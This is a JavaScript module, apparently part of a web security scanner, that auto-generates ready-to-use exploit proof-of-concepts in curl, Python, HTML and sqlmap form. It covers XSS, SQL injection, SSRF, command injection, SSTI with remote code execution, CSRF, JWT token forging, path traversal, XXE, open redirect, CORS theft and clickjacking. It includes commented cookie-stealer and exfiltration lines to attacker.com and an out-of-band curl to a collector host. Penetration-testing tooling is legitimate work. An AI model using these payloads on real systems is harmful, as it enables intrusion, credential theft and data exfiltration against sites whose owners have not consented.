/**
 * Exploit PoC Generator
 * Auto-generates proof-of-concept exploit code for confirmed vulnerabilities.
 * Outputs ready-to-use scripts in multiple formats (curl, Python, JS, HTML).
 */

const { makeResult } = require('./utils');

// PoC templates by vulnerability type
const POC_TEMPLATES = {

    xss: {
        html: (data) => `<!-- XSS PoC — ${data.target} -->
<!-- Parameter: ${data.parameter} -->
<html>
<head><title>XSS PoC</title></head>
<body>
<h2>XSS Proof of Concept</h2>
<p>Target: ${data.target}</p>
<p>Parameter: ${data.parameter}</p>

<!-- Method 1: Direct link -->
<a href="${data.exploitUrl}" target="_blank">Click to trigger XSS</a>

<!-- Method 2: Auto-redirect -->
<script>
// Uncomment to auto-exploit:
// window.location = "${data.exploitUrl}";
</script>

<!-- Method 3: Cookie stealer payload -->
<script>
// Replace with your collector URL:
// var payload = '<script>new Image().src="https://attacker.com/collect?c="+document.cookie<\\/script>';
// var url = "${data.baseUrl}?${data.parameter}=" + encodeURIComponent(payload);
// window.location = url;
</script>
</body>
</html>`,

        curl: (data) => `# XSS PoC — ${data.target}
# Parameter: ${data.parameter}
curl -v "${data.exploitUrl}"`,

        python: (data) => `#!/usr/bin/env python3
"""XSS PoC — ${data.target}"""
import requests

TARGET = "${data.baseUrl}"
PARAM = "${data.parameter}"
PAYLOAD = "${data.payload}"

# Reflected XSS test
resp = requests.get(TARGET, params={PARAM: PAYLOAD})
if PAYLOAD in resp.text:
    print(f"[+] XSS CONFIRMED — payload reflected in response")
    print(f"[+] URL: {resp.url}")
else:
    print("[-] Payload not reflected")
`
    },

    sqli: {
        python: (data) => `#!/usr/bin/env python3
"""SQL Injection PoC — ${data.target}"""
import requests
import time

TARGET = "${data.baseUrl}"
PARAM = "${data.parameter}"

# Error-based test
payloads = {
    "Single Quote": "'",
    "OR True": "' OR '1'='1",
    "UNION 5 cols": "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "Time-based": "' AND SLEEP(5)--",
}

for name, payload in payloads.items():
    start = time.time()
    resp = requests.get(TARGET, params={PARAM: payload})
    elapsed = time.time() - start

    # Check for SQL errors
    sql_errors = ['SQL syntax', 'mysql_', 'pg_', 'ORA-', 'ODBC', 'SQLite']
    found = [e for e in sql_errors if e.lower() in resp.text.lower()]

    if found:
        print(f"[+] {name}: SQL ERROR detected — {found[0]}")
    elif elapsed > 4:
        print(f"[+] {name}: TIME DELAY {elapsed:.1f}s — blind SQLi likely")
    elif resp.status_code == 500:
        print(f"[?] {name}: Server error (500)")
    else:
        print(f"[-] {name}: No indication")

# Boolean-based blind detection
resp_true = requests.get(TARGET, params={PARAM: "' AND 1=1--"})
resp_false = requests.get(TARGET, params={PARAM: "' AND 1=2--"})
if len(resp_true.text) != len(resp_false.text):
    diff = abs(len(resp_true.text) - len(resp_false.text))
    print(f"[+] Boolean blind: response length differs by {diff} bytes")
`,

        curl: (data) => `# SQLi PoC — ${data.target}
# Error-based
curl -v "${data.baseUrl}?${data.parameter}='"

# Boolean blind
curl -s "${data.baseUrl}?${data.parameter}=' AND 1=1--" | wc -c
curl -s "${data.baseUrl}?${data.parameter}=' AND 1=2--" | wc -c

# Time-based blind (MySQL)
time curl -s "${data.baseUrl}?${data.parameter}=' AND SLEEP(5)--"

# UNION-based
curl -v "${data.baseUrl}?${data.parameter}=' UNION SELECT NULL,NULL,NULL--"`,

        sqlmap: (data) => `# SQLMap automation
sqlmap -u "${data.baseUrl}?${data.parameter}=1" \\
    --batch --level=5 --risk=3 \\
    --threads=10 --random-agent \\
    --dbs

# Dump specific database
# sqlmap -u "${data.baseUrl}?${data.parameter}=1" -D <dbname> --tables --dump`
    },

    ssrf: {
        python: (data) => `#!/usr/bin/env python3
"""SSRF PoC — ${data.target}"""
import requests

TARGET = "${data.baseUrl}"
PARAM = "${data.parameter}"

# Internal service enumeration
internal_targets = [
    "http://127.0.0.1:80",
    "http://localhost:8080",
    "http://169.254.169.254/latest/meta-data/",  # AWS metadata
    "http://metadata.google.internal/computeMetadata/v1/", # GCP
    "http://169.254.169.254/metadata/v1/", # DigitalOcean
    "http://[::1]:80",
    "http://0.0.0.0:80",
    "http://127.0.0.1:3306", # MySQL
    "http://127.0.0.1:6379", # Redis
    "http://127.0.0.1:27017", # MongoDB
]

for target in internal_targets:
    resp = requests.get(TARGET, params={PARAM: target}, timeout=10)
    if resp.status_code == 200 and len(resp.text) > 0:
        print(f"[+] {target} — {resp.status_code} ({len(resp.text)} bytes)")
    else:
        print(f"[-] {target} — {resp.status_code}")
`,

        curl: (data) => `# SSRF PoC — ${data.target}
# AWS metadata
curl -v "${data.baseUrl}?${data.parameter}=http://169.254.169.254/latest/meta-data/"

# Internal service scan
curl -v "${data.baseUrl}?${data.parameter}=http://127.0.0.1:6379/"
curl -v "${data.baseUrl}?${data.parameter}=http://127.0.0.1:27017/"`
    },

    commandInjection: {
        python: (data) => `#!/usr/bin/env python3
"""Command Injection PoC — ${data.target}"""
import requests

TARGET = "${data.baseUrl}"
PARAM = "${data.parameter}"

# OS command injection payloads
payloads = {
    "Semicolon": "; id",
    "Pipe": "| id",
    "Backtick": "\`id\`",
    "Dollar": "$(id)",
    "Newline": "\\nid",
    "AND": "&& id",
    "OR": "|| id",
}

for name, payload in payloads.items():
    resp = requests.get(TARGET, params={PARAM: payload})
    if 'uid=' in resp.text:
        print(f"[+] {name}: COMMAND EXECUTION CONFIRMED — uid= found")
        print(f"    Response excerpt: {resp.text[:200]}")
    elif resp.status_code == 500:
        print(f"[?] {name}: Server error — possible injection")
    else:
        print(f"[-] {name}: No indication")

# Blind detection via time delay
import time
for payload in ["; sleep 5", "| sleep 5", "$(sleep 5)", "\`sleep 5\`"]:
    start = time.time()
    resp = requests.get(TARGET, params={PARAM: payload}, timeout=15)
    elapsed = time.time() - start
    if elapsed > 4:
        print(f"[+] Blind CMDi: {payload} caused {elapsed:.1f}s delay")
`,

        curl: (data) => `# Command Injection PoC — ${data.target}
curl -v "${data.baseUrl}?${data.parameter}=;id"
curl -v "${data.baseUrl}?${data.parameter}=|cat /etc/passwd"

# Blind (time-based)
time curl -s "${data.baseUrl}?${data.parameter}=;sleep 5"

# Out-of-band (replace with your Burp Collaborator/webhook)
curl -v "${data.baseUrl}?${data.parameter}=;curl https://your-collector.com/\$(whoami)"`
    },

    ssti: {
        python: (data) => `#!/usr/bin/env python3
"""SSTI PoC — ${data.target}"""
import requests

TARGET = "${data.baseUrl}"
PARAM = "${data.parameter}"

# Template engine detection
probes = {
    "Jinja2/Twig": "{{7*7}}",
    "Mako": "\${7*7}",
    "ERB": "<%= 7*7 %>",
    "Pebble": "{% set x=7*7 %}{{x}}",
    "Smarty": "{7*7}",
    "Tornado": "{% import os %}{{os.popen('id').read()}}",
}

for engine, payload in probes.items():
    resp = requests.get(TARGET, params={PARAM: payload})
    if '49' in resp.text:
        print(f"[+] {engine}: Template expression evaluated (49 in response)")

        # Escalation payloads
        if 'Jinja2' in engine:
            rce_payload = "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}"
            rce_resp = requests.get(TARGET, params={PARAM: rce_payload})
            if 'uid=' in rce_resp.text:
                print(f"[!!!] RCE CONFIRMED via {engine}")
`,

        curl: (data) => `# SSTI PoC — ${data.target}
# Detection
curl -v "${data.baseUrl}?${data.parameter}={{7*7}}"
curl -v "${data.baseUrl}?${data.parameter}=\${7*7}"

# Jinja2 RCE
curl -v "${data.baseUrl}?${data.parameter}={{config.__class__.__init__.__globals__['os'].popen('id').read()}}"`
    },

    csrf: {
        html: (data) => `<!-- CSRF PoC — ${data.target} -->
<html>
<head><title>CSRF PoC</title></head>
<body>
<h2>CSRF Proof of Concept</h2>
<p>This page auto-submits a forged request to: ${data.action}</p>

<form id="csrf-form" action="${data.action}" method="${data.method || 'POST'}">
${(data.fields || []).map(f => `  <input type="hidden" name="${f.name}" value="${f.value || 'attacker-controlled'}" />`).join('\n')}
</form>

<script>
  // Auto-submit on page load
  document.getElementById('csrf-form').submit();
</script>

<!-- Alternative: Image-based GET CSRF -->
<!-- <img src="${data.action}?${(data.fields || []).map(f => f.name + '=' + (f.value || 'test')).join('&')}" style="display:none" /> -->
</body>
</html>`,
    },

    jwt: {
        python: (data) => `#!/usr/bin/env python3
"""JWT Attack PoC — ${data.target}"""
import base64
import json
import hmac
import hashlib

TOKEN = "${data.token || 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyIn0.xxx'}"

# Decode JWT
parts = TOKEN.split('.')
header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))

print(f"Header: {json.dumps(header, indent=2)}")
print(f"Payload: {json.dumps(payload, indent=2)}")

# Attack 1: Algorithm None
header_none = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b'=').decode()
payload_admin = base64.urlsafe_b64encode(json.dumps({**payload, "role": "admin", "sub": "admin"}).encode()).rstrip(b'=').decode()
forged_none = f"{header_none}.{payload_admin}."
print(f"\\n[*] Algorithm None token: {forged_none}")

# Attack 2: Weak secret brute force
common_secrets = ["secret", "password", "123456", "admin", "key", "jwt_secret", "changeme"]
for secret in common_secrets:
    sig = base64.urlsafe_b64encode(
        hmac.new(secret.encode(), f"{parts[0]}.{parts[1]}".encode(), hashlib.sha256).digest()
    ).rstrip(b'=').decode()
    if sig == parts[2]:
        print(f"[+] SECRET FOUND: {secret}")
        # Forge admin token
        forged = f"{parts[0]}.{payload_admin}." + base64.urlsafe_b64encode(
            hmac.new(secret.encode(), f"{parts[0]}.{payload_admin}".encode(), hashlib.sha256).digest()
        ).rstrip(b'=').decode()
        print(f"[+] Forged admin token: {forged}")
        break
`,
    },

    pathTraversal: {
        curl: (data) => `# Path Traversal PoC — ${data.target}
# Linux
curl -v "${data.baseUrl}?${data.parameter}=../../../etc/passwd"
curl -v "${data.baseUrl}?${data.parameter}=....//....//....//etc/passwd"
curl -v "${data.baseUrl}?${data.parameter}=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"

# Windows
curl -v "${data.baseUrl}?${data.parameter}=..\\..\\..\\windows\\win.ini"
curl -v "${data.baseUrl}?${data.parameter}=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts"

# Null byte (older PHP)
curl -v "${data.baseUrl}?${data.parameter}=../../../etc/passwd%00"`,

        python: (data) => `#!/usr/bin/env python3
"""Path Traversal PoC — ${data.target}"""
import requests

TARGET = "${data.baseUrl}"
PARAM = "${data.parameter}"

files = [
    ("../../../etc/passwd", "root:"),
    ("../../../etc/shadow", "root:"),
    ("../../../etc/hosts", "localhost"),
    ("..\\\\..\\\\..\\\\windows\\\\win.ini", "[extensions]"),
    ("../../../proc/self/environ", "PATH="),
    ("../../../var/log/apache2/access.log", "GET"),
]

for path, marker in files:
    resp = requests.get(TARGET, params={PARAM: path})
    if marker in resp.text:
        print(f"[+] READ: {path}")
        print(f"    Content: {resp.text[:200]}")
`
    },

    xxe: {
        python: (data) => `#!/usr/bin/env python3
"""XXE Injection PoC — ${data.target}"""
import requests

TARGET = "${data.target}"

# File read via XXE
xxe_payload = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <data>&xxe;</data>
</root>"""

resp = requests.post(TARGET, data=xxe_payload,
                     headers={"Content-Type": "application/xml"})
if "root:" in resp.text:
    print("[+] XXE FILE READ CONFIRMED — /etc/passwd retrieved")
    print(resp.text[:500])

# SSRF via XXE
xxe_ssrf = """<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>"""

resp2 = requests.post(TARGET, data=xxe_ssrf,
                      headers={"Content-Type": "application/xml"})
print(f"[*] XXE SSRF response: {resp2.text[:300]}")
`,
    },

    redirect: {
        html: (data) => `<!-- Open Redirect PoC — ${data.target} -->
<html>
<body>
<h2>Open Redirect PoC</h2>
<p>This link redirects to an attacker-controlled site:</p>
<a href="${data.exploitUrl}">Click me (redirects to evil.com)</a>

<!-- OAuth token theft scenario -->
<p>OAuth scenario: <a href="${data.baseUrl}?${data.parameter}=https://evil.com/capture">Steal OAuth code</a></p>
</body>
</html>`,

        curl: (data) => `# Open Redirect PoC — ${data.target}
curl -v -L "${data.baseUrl}?${data.parameter}=https://evil.com"
curl -v -L "${data.baseUrl}?${data.parameter}=//evil.com"
curl -v -L "${data.baseUrl}?${data.parameter}=/\\evil.com"`,
    },

    cors: {
        html: (data) => `<!-- CORS Misconfiguration PoC — ${data.target} -->
<html>
<body>
<h2>CORS PoC — Cross-Origin Data Theft</h2>
<script>
var url = "${data.target}";
var xhr = new XMLHttpRequest();
xhr.open("GET", url, true);
xhr.withCredentials = true;
xhr.onreadystatechange = function() {
    if (xhr.readyState === 4) {
        console.log("Status:", xhr.status);
        console.log("Response:", xhr.responseText);
        // Exfiltrate to attacker server:
        // fetch("https://attacker.com/collect", {method:"POST", body: xhr.responseText});
    }
};
xhr.send();
</script>
</body>
</html>`,
    },

    clickjacking: {
        html: (data) => `<!-- Clickjacking PoC — ${data.target} -->
<html>
<head>
<style>
    iframe { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0.0001; z-index: 2; }
    .decoy { position: absolute; top: 300px; left: 50px; z-index: 1; }
    .decoy button { font-size: 24px; padding: 15px 30px; cursor: pointer; }
</style>
</head>
<body>
<h2>Clickjacking PoC</h2>
<div class="decoy">
    <button>Click here to win a prize!</button>
</div>
<iframe src="${data.target}"></iframe>
</body>
</html>`,
    },
};

/**
 * Extract exploitable data from a finding
 */
function extractExploitData(finding, targetUrl) {
    const data = {
        target: targetUrl,
        baseUrl: targetUrl.split('?')[0],
        module: finding.module,
        title: finding.title,
        severity: finding.severity,
    };

    if (finding.details) {
        if (finding.details.parameter) data.parameter = finding.details.parameter;
        if (finding.details.payload) data.payload = finding.details.payload;
        if (finding.details.token) data.token = finding.details.token;
        if (finding.details.action) data.action = finding.details.action;
        if (finding.details.method) data.method = finding.details.method;
        if (finding.details.fields) data.fields = finding.details.fields;
    }

    // Build exploit URL for reflection-based vulns
    if (data.parameter && data.payload) {
        try {
            const url = new URL(targetUrl);
            url.searchParams.set(data.parameter, data.payload);
            data.exploitUrl = url.toString();
        } catch { data.exploitUrl = targetUrl; }
    }

    return data;
}

/**
 * Generate PoC for a specific finding
 */
function generatePoC(finding, targetUrl) {
    const data = extractExploitData(finding, targetUrl);
    const mod = finding.module;
    const templates = POC_TEMPLATES[mod];
    const pocs = [];

    if (!templates) {
        // Generic PoC
        pocs.push({
            format: 'curl',
            code: `# Generic PoC — ${mod}: ${finding.title}\ncurl -v "${targetUrl}"${data.parameter ? `\n# With payload:\ncurl -v "${data.exploitUrl || targetUrl}"` : ''}`
        });
        return pocs;
    }

    for (const [format, template] of Object.entries(templates)) {
        try {
            pocs.push({ format, code: template(data) });
        } catch { }
    }

    return pocs;
}

/**
 * Main PoC generator function
 */
async function generateExploits(targetUrl, allResults) {
    const results = [];
    results._requestLog = [];

    const exploitableFindings = [];

    for (const [mod, findings] of Object.entries(allResults)) {
        for (const finding of findings) {
            if (['critical', 'high', 'medium'].includes(finding.severity) &&
                !finding.title?.toLowerCase().includes('no ') &&
                !finding.title?.toLowerCase().includes('not found') &&
                !finding.title?.toLowerCase().includes('not detected')) {
                exploitableFindings.push({ ...finding, module: finding.module || mod });
            }
        }
    }

    if (exploitableFindings.length === 0) {
        results.push(makeResult('poc-generator', 'No exploitable findings for PoC generation', 'info',
            'No medium+ severity findings available to generate proof-of-concept exploits.'));
        return results;
    }

    // Generate PoCs for top findings
    let pocCount = 0;
    const processed = new Set();

    // Sort by severity
    const sevOrder = { critical: 0, high: 1, medium: 2 };
    exploitableFindings.sort((a, b) => (sevOrder[a.severity] || 3) - (sevOrder[b.severity] || 3));

    for (const finding of exploitableFindings.slice(0, 15)) {
        const key = `${finding.module}:${finding.title}`;
        if (processed.has(key)) continue;
        processed.add(key);

        const pocs = generatePoC(finding, targetUrl);

        if (pocs.length > 0) {
            pocCount++;
            const pocText = pocs.map(p => `━━━ ${p.format.toUpperCase()} ━━━\n${p.code}`).join('\n\n');

            results.push(makeResult('poc-generator',
                `🎯 PoC: ${finding.module} — ${finding.title}`,
                finding.severity,
                `Auto-generated exploit PoC:\n\n${pocText}`,
                {
                    type: 'poc',
                    module: finding.module,
                    finding: finding.title,
                    formats: pocs.map(p => p.format),
                    pocs: pocs
                }
            ));
        }
    }

    // Summary
    results.push(makeResult('poc-generator',
        `🛠️ Generated ${pocCount} Exploit PoCs`,
        pocCount > 0 ? 'info' : 'info',
        `Created proof-of-concept exploits for ${pocCount} of ${exploitableFindings.length} exploitable findings.\n` +
        `Formats: curl, Python, HTML, SQLMap (where applicable).\n\n` +
        `⚠️ These PoCs are for authorized testing only. Unauthorized use is illegal.`,
        { type: 'poc_summary', totalGenerated: pocCount, totalExploitable: exploitableFindings.length }
    ));

    return results;
}

module.exports = { generateExploits, generatePoC };
